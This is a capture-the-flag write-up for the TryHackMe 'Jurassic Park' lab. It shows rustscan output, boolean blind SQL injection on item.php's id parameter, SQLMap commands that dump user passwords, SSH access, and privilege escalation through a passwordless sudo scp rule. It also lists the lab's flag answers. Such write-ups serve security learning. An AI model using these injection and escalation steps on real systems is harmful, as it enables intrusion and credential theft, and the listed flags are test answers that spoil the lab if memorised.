# Jurassic Park

## Information

- Lab: [Jurassic Park](https://tryhackme.com/room/jurassicpark)
- Category: Web + Boot2Root
- Difficulty: Hard
- Description:

```text
This medium-hard task will require you to enumerate the web application, get credentials to the server and find four flags hidden around the file system. Oh, Dennis Nedry has helped us to secure the app too.
```

## Kill Chain

1. Scan all ports with rustscan → find port 22 (SSH) and port 80 (HTTP) open.
2. Browse the web app, find `item.php?id=3`, test for IDOR (fails) and SQL injection (works).
3. Confirm Boolean-based Blind SQLi on the `id` parameter.
4. Use SQLMap to dump databases, tables, and data → find the `park` database, `items` and `users` tables.
5. Read a hidden note in the `items` table and recover Dennis' password from the `users` table.
6. SSH into the server as `dennis` using the found password.
7. Find flag 1 directly in Dennis' home folder.
8. Check `/etc/os-release` to get the system version.
9. Check Dennis' bash history → find flag 3 and a hint about flag 5's location.
10. Use `find / -iname "*flag*"` to locate flag 2 in `/boot/grub/fonts/flagTwo.txt`.
11. Run `sudo -l` → find Dennis can run `scp` as root with no password.
12. Abuse that `scp` rule to copy `/root/flag5.txt` to Dennis' home folder and read flag 5.

## Solution

After getting the target IP, the first step was finding open ports with rustscan:

```sh
rustscan -a <IP> -r 1-65535 -- -sC -sV
```

Two ports were open: `22` (SSH) and `80` (HTTP):

```sh
...

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 7.2p2 Ubuntu 4ubuntu2.6 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 5d:5d:be:65:63:1e:c8:2b:9c:23:2b:e4:f7:33:53:f6 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQChn1kPocT75zsn3sWlgVpKDvw5TynV94J80V2b7UrgOKttua5tBHq0NZfmeP4Ie9Qw36X1v+ZorN6f1rTWcDana3U1/pGh12wWukbQmJvD+eN4UjkPUkIdcuZyWbKRBl7QS/TcTGFDb+3YgEoTQcmRLocdPC4YeEYdufZRpCC7e+Oij4ftZ+3W0fp6eVQPRcLCYFHJfqBsKlz6HTMTmP/APzL2u7NHYrQ3D8DYXhMqbgEUsATDpeQpsuKEacgTDzFPf6VkQ6mNuvWPiAxcwLItCHUqkDJY5bnULxtuw1xDOzpJ0/1wZ7aAZB46rm/2Pzc32X0VQAqnQS4HLp65aZY3
|   256 87:a3:c0:a4:01:93:a0:c8:b1:6d:32:d0:5b:02:34:dd (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBPFiTS6udZhBISNxp72NpYv2CBfKtzrr2AtAKu9lEeVxpgYvIR6gf49l8K0qxsGAL9U1acFfM++07jJYmPrRUtM=
|   256 fd:db:83:5d:fa:99:26:dd:e6:2f:e3:22:8f:6a:3b:0f (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDxgFeyoyo79rFEUh1Cr1kvviCRD2aJhMSUlqPqUKSJ7
80/tcp open  http    syn-ack ttl 62 Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Jarassic Park
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-favicon: Unknown favicon MD5: 019A6B943FC3AAA6D09FBA3C139A909A
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

...
```

Opening `http://<IP>` in the browser showed a shop selling Jurassic Park tour packages.

![alt text](images/image.png)

I picked a random package:

![alt text](images/image-1.png)

And right away I noticed the product URL:

```text
http://<IP>/item.php?id=3
```

This looked like a good attack point for `IDOR` or `SQL Injection`.

I tried `IDOR` first, changing the id to 4, 5, 0, etc., but all returned `No results found...`

Going back to the original product (id=3) and adding a single quote `'` after it:

![alt text](images/image-2.png)

This looked like a good sign that the attack path really was `SQLi`, so I tried further:

```text
id=3 AND 1=1
```

![alt text](images/image-3.png)

```text
id=3 AND 1=0
```

![alt text](images/image-4.png)

This confirmed a Blind SQLi (Boolean-based) vulnerability on the `id` parameter. Instead of exploiting it manually, I used `SQLMap`.

First, I listed the available databases:

```sh
sqlmap -u "http://<IP>/item.php?id=3" --level=2 --dbs --batch 
```

```sh
available databases [5]:
[*] information_schema
[*] mysql
[*] park
[*] performance_schema
[*] sys
```

All of these except `park` are default system databases.

So here's the answer to the first question:

```text
What is the name of the SQL database serving the shop information?
```

*Answer: park*

Next, I listed the tables in the `park` database:

```sh
sqlmap -u "http://<IP>/item.php?id=3" --level=2 -D "park" --tables --batch  
```

```text
Database: park
[2 tables]
+-------+
| items |
| users |
+-------+
```

There are 2 tables, `items` and `users`. I dumped both:

```sh
sqlmap -u "http://<IP>/item.php?id=3" --level=2 -D "park" -T "items","users" --dump --batch
```

```text
Database: park
Table: items
[5 entries]
+-----+------+--------+-------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+
| id  | sold | price  | package     | information                                                                                                                                                                            |
+-----+------+--------+-------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+
| 1   | 4    | 500000 | Gold        | Childen under 5 can attend free of charge and will be eaten for free. This package includes a dinosaur lunch, tour around the park AND a FREE dinosaur egg from a dino of your choice! |
| 2   | 11   | 250000 | Bronse      | Children under 5 can attend free of charge and eat free. This package includes a tour around the park and a dinosaur lunch! Try different dino's and rate the best tasting one!        |
| 3   | 27   | 100000 | Basic       | Children under 5 can attend for free and eat free. This package will include a basic tour around the park in the brand new automated cars!                                             |
| 5   | 0    | 0      | Development | Dennis, why have you blocked these characters: ' # DROP - username @ ---- Is this our WAF now?                                                                                         |
| 100 | -1   | -1     | ...         | Nope                                                                                                                                                                                   |
+-----+------+--------+-------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+
```

```text
Database: park
Table: users
[2 entries]
+----+-----------+----------+
| id | password  | username |
+----+-----------+----------+
| 1  | D0nt3ATM3 |          |
| 2  | ih8dinos  |          |
+----+-----------+----------+
```

This gives the answers to two questions:

```text
How many columns does the table have?
```

*Answer: 5*

```text
What is Dennis' password?
```

*Answer: ih8dinos*

With Dennis' password and SSH open on port 22, I connected to the target as Dennis:

```sh
ssh dennis@10.49.154.241 
```

![alt text](images/image-5.png)

Now I had a shell. The first flag was right in Dennis' `/home` folder:

```sh
dennis@ip-<IP>:~$ ls
flag1.txt  test.sh
dennis@ip-<IP>:~$ cat flag1.txt 
Congrats on finding the first flag.. But what about the rest? :O

b89f2d69c56b9981ac92dd267f
```

```text
What are the contents of the first flag?
```

*Answer: b89f2d69c56b9981ac92dd267f*

For the system version question, I checked:

```sh
cat /etc/os-release
```

```text
NAME="Ubuntu"
VERSION="16.04.5 LTS (Xenial Xerus)"
ID=ubuntu
ID_LIKE=debian
PRETTY_NAME="Ubuntu 16.04.5 LTS"
VERSION_ID="16.04"
HOME_URL="http://www.ubuntu.com/"
SUPPORT_URL="http://help.ubuntu.com/"
BUG_REPORT_URL="http://bugs.launchpad.net/ubuntu/"
VERSION_CODENAME=xenial
UBUNTU_CODENAME=xenial
```

```text
What is the system version?
```

*Answer: Ubuntu 16.04*

I didn't have an idea for flag 2 yet, so I checked Dennis' bash history to see if there was anything interesting.

![alt text](images/image-6.png)

That gave me the answer to this question:

```text
What are the contents of the third flag?
```

*Answer: b4973bbc9053807856ec815db25fb3f1*

From the bash history, I also learned that flag 5 was in `/root/flag5.txt`, but I set that aside for now and looked for flag 2 first.

After some searching, I found flag 2 with:

```sh
find / -iname "*flag*" 2>/dev/null
```

![alt text](images/image-8.png)

Flag 2 was in `/boot/grub/fonts/flagTwo.txt`

```text
What are the contents of the second flag?
```

*Answer: 96ccd6b429be8c9a4b501c7a0b117b0a*

Finally, flag 5. I couldn't just `cat /root/flag5.txt` since I didn't have permission.

I checked `sudo -l`:

![alt text](images/image-9.png)

Dennis could run `scp` as root without a password.

Recalling the bash history, the `scp` command had been used to copy `flag5.txt` from the root machine to `ben`'s machine.

I did the same thing, copying `flag5.txt` to Dennis' machine:

```sh
sudo scp /root/flag5.txt dennis@<IP>:~/
```

I entered Dennis' password from before, and got the last flag.

![alt text](images/image-10.png)

```text
What are the contents of the fifth flag?
```

*Answer: 2a7074e491fcacc7eeba97808dc5e2ec*

The lab is solved!

## What I learned

- Always test URL parameters like `item.php?id=3` for both IDOR and SQL injection.
- A single quote `'` is a quick, simple way to spot a possible SQLi vulnerability.
- SQLMap can automate the whole process: finding databases, tables, and dumping data.
- Leftover notes in database fields (like the WAF hint) and shell history files often leak useful clues.
- `find / -iname "*flag*"` is a fast way to search the whole filesystem for specific files.
- Always check `sudo -l` — misconfigured sudo rules (like passwordless `scp`) are a common path to root.